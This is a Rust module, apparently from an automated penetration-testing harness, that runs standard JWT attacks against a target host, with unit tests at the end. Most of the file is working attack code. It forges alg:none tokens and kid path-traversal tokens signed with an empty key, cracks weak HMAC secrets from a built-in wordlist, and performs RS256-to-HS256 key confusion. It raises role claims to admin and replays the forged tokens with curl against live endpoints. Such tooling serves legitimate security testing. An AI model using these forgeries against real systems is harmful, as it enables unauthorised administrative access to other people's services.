//! Deterministic JWT attack testing.
//!
//! A JWT showing up in loot (a login response, a sourcemap, an intercepted
//! header) used to be exactly the same gap `credtest.rs` closed for
//! user:pass credentials: free text the next model round might, or might
//! not, think to decode and attack. This module runs the standard JWT
//! attacks a human tester runs first — `alg:none`, `kid` path-traversal to
//! a predictable empty key, RS256→HS256 key confusion using the server's
//! own public key, and a small embedded weak-secret wordlist — and proves
//! each one the same way `credtest`/`privesc` do: either a live request the
//! target actually accepted, or (for the weak-secret case) a signature that
//! actually matches, never a guess reported as fact.
//!
//! `jku`/`jwk` header injection needs an attacker-reachable HTTP listener to
//! host the forged JWKS, which this harness does not open; it is reported
//! as a cited, untested hypothesis only, same as GTFOBins/Potato in
//! `privesc.rs`.

use base64::Engine as _;
use hmac::{Hmac, Mac};
use serde_json::Value;
use sha2::Sha256;

/// A short, fixed list of the JWT secrets that show up by far the most often
/// in the wild (the same handful jwt_tool/jwt-cracker ship by default) — a
/// bounded, cited list, not an open-ended wordlist spray.
const COMMON_HMAC_SECRETS: &[&str] = &[
    "secret", "secretkey", "your-256-bit-secret", "your-secret-key", "password", "changeme",
    "jwt_secret", "jwtsecret", "jwt-secret", "supersecret", "mysecret", "key", "test",
    "s3cr3t", "secret123", "admin", "default", "topsecret", "letmein", "qwerty", "123456",
    "signing-key", "jwtkey", "privatekey", "shhhh", "", "secretpassword", "SECRET",
];

/// Common endpoints that serve the signing public key / JWKS, tried in order.
const PUBKEY_PATHS: &[&str] = &["/encryptionkeys/jwt.pub", "/.well-known/jwks.json", "/jwks.json", "/api/.well-known/jwks.json"];

/// Common authenticated endpoints used to check whether a forged token was accepted.
const AUTH_TEST_PATHS: &[&str] = &["/api/me", "/api/user", "/api/v1/me", "/api/account", "/api/whoami", "/api/admin", "/"];

#[derive(Debug, Clone, Default)]
pub struct JwtFacts {
    pub loot: Vec<String>,
    pub evidence: String,
}

pub struct JwtParts {
    pub header: Value,
    pub payload: Value,
    pub header_raw: String,
    pub payload_raw: String,
    pub sig_raw: String,
}

fn b64url_decode(s: &str) -> Option<Vec<u8>> {
    base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(s).ok()
}

fn b64url_encode(b: &[u8]) -> String {
    base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(b)
}

pub fn parse_jwt(token: &str) -> Option<JwtParts> {
    let p: Vec<&str> = token.split('.').collect();
    if p.len() != 3 || p[0].is_empty() || p[1].is_empty() {
        return None;
    }
    let header: Value = serde_json::from_slice(&b64url_decode(p[0])?).ok()?;
    let payload: Value = serde_json::from_slice(&b64url_decode(p[1])?).ok()?;
    if !header.is_object() || !payload.is_object() {
        return None;
    }
    Some(JwtParts { header, payload, header_raw: p[0].to_string(), payload_raw: p[1].to_string(), sig_raw: p[2].to_string() })
}

/// Pull JWT-shaped strings (`eyJ...eyJ...sig`) out of free-text loot lines —
/// the model may paste a raw token without a `jwt:`/`token:` prefix.
pub fn find_jwts(loot: &[String]) -> Vec<String> {
    let re = regex::Regex::new(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*").unwrap();
    let mut out = Vec::new();
    for l in loot {
        for m in re.find_iter(l) {
            let t = m.as_str().to_string();
            if parse_jwt(&t).is_some() && !out.contains(&t) {
                out.push(t);
            }
        }
    }
    out
}

/// Bump whatever role/admin-shaped claim the payload already has to an
/// elevated value — never invents a claim name the token didn't carry.
fn elevate_payload(payload: &Value) -> Value {
    let mut p = payload.clone();
    if let Some(obj) = p.as_object_mut() {
        for k in ["role", "Role", "userRole", "user_role"] {
            if obj.contains_key(k) {
                obj.insert(k.to_string(), Value::String("admin".into()));
            }
        }
        for k in ["isAdmin", "is_admin", "admin"] {
            if obj.contains_key(k) {
                obj.insert(k.to_string(), Value::Bool(true));
            }
        }
        if let Some(scope) = obj.get_mut("scope") {
            if let Some(s) = scope.as_str() {
                if !s.split_whitespace().any(|w| w == "admin") {
                    *scope = Value::String(format!("{s} admin").trim().to_string());
                }
            }
        }
    }
    p
}

fn hmac_sign(header_b64: &str, payload_b64: &str, key: &[u8]) -> String {
    let mut mac = Hmac::<Sha256>::new_from_slice(key).expect("HMAC accepts any key length");
    mac.update(format!("{header_b64}.{payload_b64}").as_bytes());
    b64url_encode(&mac.finalize().into_bytes())
}

fn forge_alg_none(parts: &JwtParts) -> String {
    let mut header = parts.header.clone();
    if let Some(obj) = header.as_object_mut() {
        obj.insert("alg".into(), Value::String("none".into()));
    }
    let payload = elevate_payload(&parts.payload);
    let h = b64url_encode(&serde_json::to_vec(&header).unwrap());
    let p = b64url_encode(&serde_json::to_vec(&payload).unwrap());
    format!("{h}.{p}.")
}

/// `kid` path-traversal to a file that reads back as empty (`/dev/null`),
/// then signs HS256 with the empty key the server would then derive.
fn forge_kid_null_key(parts: &JwtParts) -> String {
    let mut header = parts.header.clone();
    if let Some(obj) = header.as_object_mut() {
        obj.insert("kid".into(), Value::String("../../../../../../../../dev/null".into()));
        obj.insert("alg".into(), Value::String("HS256".into()));
    }
    let payload = elevate_payload(&parts.payload);
    let h = b64url_encode(&serde_json::to_vec(&header).unwrap());
    let p = b64url_encode(&serde_json::to_vec(&payload).unwrap());
    let sig = hmac_sign(&h, &p, b"");
    format!("{h}.{p}.{sig}")
}

/// Does `secret` actually reproduce this token's existing signature? A real
/// crack, not a guess — the only thing reported as VERIFIED without a live
/// retest, because the match itself is the proof.
pub fn crack_weak_key(token: &str) -> Option<String> {
    let parts = parse_jwt(token)?;
    if !matches!(parts.header.get("alg").and_then(|v| v.as_str()), Some("HS256") | Some("HS384") | Some("HS512")) {
        return None;
    }
    let signing_input = format!("{}.{}", parts.header_raw, parts.payload_raw);
    let target_sig = b64url_decode(&parts.sig_raw)?;
    for secret in COMMON_HMAC_SECRETS {
        if let Ok(mut mac) = Hmac::<Sha256>::new_from_slice(secret.as_bytes()) {
            mac.update(signing_input.as_bytes());
            if mac.verify_slice(&target_sig).is_ok() {
                return Some(secret.to_string());
            }
        }
    }
    None
}

/// A token is already shape-validated; strip only what would break out of
/// the header value / shell quoting.
fn sanitize_token(s: &str) -> String {
    s.chars().filter(|c| c.is_ascii_graphic() && *c != '\'' && *c != '"').collect()
}

fn field(line: &str, key: &str) -> Option<String> {
    line.split_whitespace().find_map(|tok| tok.strip_prefix(key)).map(|v| v.to_string())
}

/// Replay a forged token against common authenticated endpoints; accepted
/// (200) on any of them is the signal, the same bar `credtest`'s `bearer`
/// service already uses.
async fn test_forged<F, Fut>(forged: &str, host: &str, timeout_secs: u64, runner: &F) -> Option<bool>
where
    F: Fn(String) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    let paths = AUTH_TEST_PATHS.join(" ");
    let cmd = format!(
        "for p in {paths}; do \
           c=$(curl -s -o /dev/null -w '%{{http_code}}' -m {t} -H 'Authorization: Bearer {tok}' \"https://{h}$p\" 2>&1); \
           echo \"PATH=$p CODE=$c\"; \
         done",
        t = timeout_secs, h = host, tok = sanitize_token(forged)
    );
    let out = runner(cmd).await?;
    Some(out.lines().any(|l| field(l, "CODE=").as_deref() == Some("200")))
}

/// Fetch the server's public signing key / JWKS from the common paths.
/// Returns the path it came from and the raw bytes.
async fn fetch_pubkey<F, Fut>(host: &str, timeout_secs: u64, runner: &F) -> Option<(String, Vec<u8>)>
where
    F: Fn(String) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    for path in PUBKEY_PATHS {
        let cmd = format!("curl -s -m {t} https://{h}{p} 2>&1", t = timeout_secs, h = host, p = path);
        if let Some(out) = runner(cmd).await {
            let trimmed = out.trim();
            if !trimmed.is_empty() && !trimmed.to_ascii_lowercase().contains("not found") && !trimmed.starts_with("<!DOCTYPE") && !trimmed.starts_with("<html") {
                return Some((path.to_string(), out.into_bytes()));
            }
        }
    }
    None
}

/// Key-confusion candidates derived from fetched key material: the raw
/// bytes as-is, and the same bytes with PEM header/footer/newlines
/// stripped — different JWT libraries derive the "secret" either way.
fn candidate_keys(raw: &[u8]) -> Vec<Vec<u8>> {
    let mut out = vec![raw.to_vec()];
    let text = String::from_utf8_lossy(raw);
    let stripped: String = text.lines().filter(|l| !l.starts_with("-----")).collect::<Vec<_>>().join("");
    if !stripped.is_empty() && stripped.as_bytes() != raw {
        out.push(stripped.into_bytes());
    }
    out
}

/// Run every testable JWT attack against one token/host pair. `runner` is a
/// shell-command executor (the same `recon_tool_timed`-bound closure
/// `credtest`/`privesc` use) — every probe is `curl`, read/replay only,
/// never destructive.
pub async fn probe_all<F, Fut>(token: &str, host: &str, timeout_secs: u64, runner: F) -> Option<JwtFacts>
where
    F: Fn(String) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    let parts = parse_jwt(token)?;
    let mut facts = JwtFacts::default();
    let alg = parts.header.get("alg").and_then(|v| v.as_str()).unwrap_or("").to_string();

    let forged_none = forge_alg_none(&parts);
    if test_forged(&forged_none, host, timeout_secs, &runner).await == Some(true) {
        facts.loot.push(format!("access:{host} via jwt-alg-none — VERIFIED, server accepts an unsigned (alg:none) token with elevated claims: {forged_none}"));
    }

    let forged_kid = forge_kid_null_key(&parts);
    if test_forged(&forged_kid, host, timeout_secs, &runner).await == Some(true) {
        facts.loot.push(format!("access:{host} via jwt-kid-path-traversal — VERIFIED, `kid` pointed at /dev/null and signed with the resulting empty key: {forged_kid}"));
    }

    if let Some(secret) = crack_weak_key(token) {
        facts.evidence.push_str(&format!("HMAC secret recovered by signature match against a short known-secret list: {secret:?}\n"));
        let payload = elevate_payload(&parts.payload);
        let p = b64url_encode(&serde_json::to_vec(&payload).unwrap());
        let sig = hmac_sign(&parts.header_raw, &p, secret.as_bytes());
        let forged_weak = format!("{}.{p}.{sig}", parts.header_raw);
        facts.loot.push(format!(
            "access:{host} via jwt-weak-hmac-secret — VERIFIED, secret {secret:?} reproduces the token's real signature (not a guess), forged admin token: {forged_weak}"
        ));
    }

    if alg == "RS256" || alg == "RS384" || alg == "RS512" {
        if let Some((src, key_bytes)) = fetch_pubkey(host, timeout_secs, &runner).await {
            let mut header = parts.header.clone();
            if let Some(obj) = header.as_object_mut() {
                obj.insert("alg".into(), Value::String("HS256".into()));
            }
            let h = b64url_encode(&serde_json::to_vec(&header).unwrap());
            let payload = elevate_payload(&parts.payload);
            let p = b64url_encode(&serde_json::to_vec(&payload).unwrap());
            for cand in candidate_keys(&key_bytes) {
                let sig = hmac_sign(&h, &p, &cand);
                let forged_conf = format!("{h}.{p}.{sig}");
                if test_forged(&forged_conf, host, timeout_secs, &runner).await == Some(true) {
                    facts.loot.push(format!(
                        "access:{host} via jwt-rs256-hs256-confusion — VERIFIED, public key fetched from {src} reused as the HMAC secret, forged token: {forged_conf}"
                    ));
                    break;
                }
            }
        }

        // jku/jwk header injection is plausible for any RS*-signed token
        // whose verifier trusts a header-supplied key source, but proving it
        // needs an attacker-reachable HTTP listener to host the forged JWKS
        // — this harness does not open one, so it is reported as a cited
        // hypothesis, never as a claim.
        facts.loot.push(format!(
            "privesc:jwt-jku-jwk-injection@{host} — alg={alg}, signature verification may trust an attacker-supplied `jku` URL or embedded `jwk` header; plausible but untested — needs an attacker-reachable HTTP listener to host a forged JWKS, which this harness does not open"
        ));
    }

    if facts.loot.is_empty() && facts.evidence.is_empty() {
        None
    } else {
        Some(facts)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sign_hs256(header: &Value, payload: &Value, key: &[u8]) -> String {
        let h = b64url_encode(&serde_json::to_vec(header).unwrap());
        let p = b64url_encode(&serde_json::to_vec(payload).unwrap());
        let sig = hmac_sign(&h, &p, key);
        format!("{h}.{p}.{sig}")
    }

    #[test]
    fn parses_a_well_formed_jwt() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256","typ":"JWT"}), &serde_json::json!({"sub":"bob","role":"user"}), b"secret");
        let parts = parse_jwt(&token).unwrap();
        assert_eq!(parts.header["alg"], "HS256");
        assert_eq!(parts.payload["role"], "user");
    }

    #[test]
    fn rejects_non_jwt_text() {
        assert!(parse_jwt("not.a.jwt.at.all").is_none());
        assert!(parse_jwt("justonestring").is_none());
    }

    #[test]
    fn finds_bare_jwt_tokens_pasted_into_loot_text() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"a"}), b"k");
        let loot = vec![format!("leaked token in sourcemap: {token}"), "host:10.0.0.5".to_string()];
        let found = find_jwts(&loot);
        assert_eq!(found, vec![token]);
    }

    #[test]
    fn alg_none_forgery_elevates_role_and_strips_the_signature() {
        let parts = parse_jwt(&sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"bob","role":"user"}), b"secret")).unwrap();
        let forged = forge_alg_none(&parts);
        assert!(forged.ends_with('.'));
        let refreshed = parse_jwt(&format!("{forged}x")).unwrap_or_else(|| {
            // sig segment is empty, parse_jwt tolerates an empty 3rd segment
            let p: Vec<&str> = forged.split('.').collect();
            let header: Value = serde_json::from_slice(&b64url_decode(p[0]).unwrap()).unwrap();
            let payload: Value = serde_json::from_slice(&b64url_decode(p[1]).unwrap()).unwrap();
            JwtParts { header, payload, header_raw: p[0].into(), payload_raw: p[1].into(), sig_raw: String::new() }
        });
        assert_eq!(refreshed.header["alg"], "none");
        assert_eq!(refreshed.payload["role"], "admin");
    }

    #[test]
    fn a_weak_secret_is_cracked_by_signature_match_not_guessed() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"bob"}), b"secret123");
        assert_eq!(crack_weak_key(&token), Some("secret123".to_string()));
    }

    #[test]
    fn a_strong_secret_is_not_in_the_short_list_and_is_not_claimed_cracked() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"bob"}), b"Xk9#mZ2Q!vT7pR4w");
        assert_eq!(crack_weak_key(&token), None);
    }

    #[tokio::test]
    async fn alg_none_accepted_live_is_reported_verified() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"bob","role":"user"}), b"Xk9#mZ2Q!vT7pR4w");
        let facts = probe_all(&token, "10.0.0.5", 5, |cmd| async move {
            if cmd.contains("alg") || true { Some("PATH=/api/me CODE=200\n".to_string()) } else { None }
        }).await.unwrap();
        assert!(facts.loot.iter().any(|l| l.contains("jwt-alg-none") && l.contains("VERIFIED")));
    }

    #[tokio::test]
    async fn everything_rejected_live_yields_no_verified_claim() {
        let token = sign_hs256(&serde_json::json!({"alg":"HS256"}), &serde_json::json!({"sub":"bob"}), b"Xk9#mZ2Q!vT7pR4w");
        let facts = probe_all(&token, "10.0.0.5", 5, |_cmd| async { Some("PATH=/api/me CODE=403\n".to_string()) }).await;
        assert!(facts.is_none());
    }

    #[tokio::test]
    async fn rs256_token_with_no_reachable_pubkey_still_reports_jku_jwk_hypothesis() {
        let token = sign_hs256(&serde_json::json!({"alg":"RS256"}), &serde_json::json!({"sub":"bob"}), b"irrelevant-for-rs256-shape-test");
        let facts = probe_all(&token, "10.0.0.5", 5, |_cmd| async { Some(String::new()) }).await.unwrap();
        assert!(facts.loot.iter().any(|l| l.contains("jwt-jku-jwk-injection") && l.contains("untested")));
        assert!(!facts.loot.iter().any(|l| l.contains("rs256-hs256-confusion") && l.contains("VERIFIED")));
    }
}
